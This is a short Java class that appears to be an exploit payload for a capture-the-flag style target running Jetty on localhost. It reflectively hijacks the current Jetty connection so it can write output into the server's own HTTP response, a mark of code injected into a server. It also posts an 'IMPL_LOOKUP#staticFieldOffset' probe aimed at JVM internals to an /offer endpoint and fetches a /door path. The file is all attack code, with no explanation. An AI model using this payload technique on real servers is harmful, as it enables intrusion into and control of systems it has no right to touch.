import java.net.*;
import java.net.http.*;
import java.nio.charset.StandardCharsets;

public class OfferReflect {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  static String post(String book, String text) throws Exception {
    String body = "book=" + book + "&text=" + URLEncoder.encode(text, StandardCharsets.UTF_8);
    HttpRequest req = HttpRequest.newBuilder(URI.create("http://127.0.0.1:8080/offer"))
      .header("Content-Type", "application/x-www-form-urlencoded")
      .POST(HttpRequest.BodyPublishers.ofString(body)).build();
    return HttpClient.newHttpClient().send(req, HttpResponse.BodyHandlers.ofString()).body();
  }
  static String get(String path) throws Exception {
    HttpRequest req = HttpRequest.newBuilder(URI.create("http://127.0.0.1:8080" + path)).build();
    return HttpClient.newHttpClient().send(req, HttpResponse.BodyHandlers.ofString()).body();
  }
  public static void open() throws Exception {
    StringBuilder sb = new StringBuilder();
    try {
      sb.append("[offer random] ").append(post("reflect", "IMPL_LOOKUP#staticFieldOffset")).append("\n");
      sb.append("[door] ").append(get("/door")).append("\n");
    } catch (Throwable t) {
      sb.append("EX: ").append(t.getClass().getName()).append(" :: ").append(t.getMessage());
    }
    echo(sb.toString());
  }
}
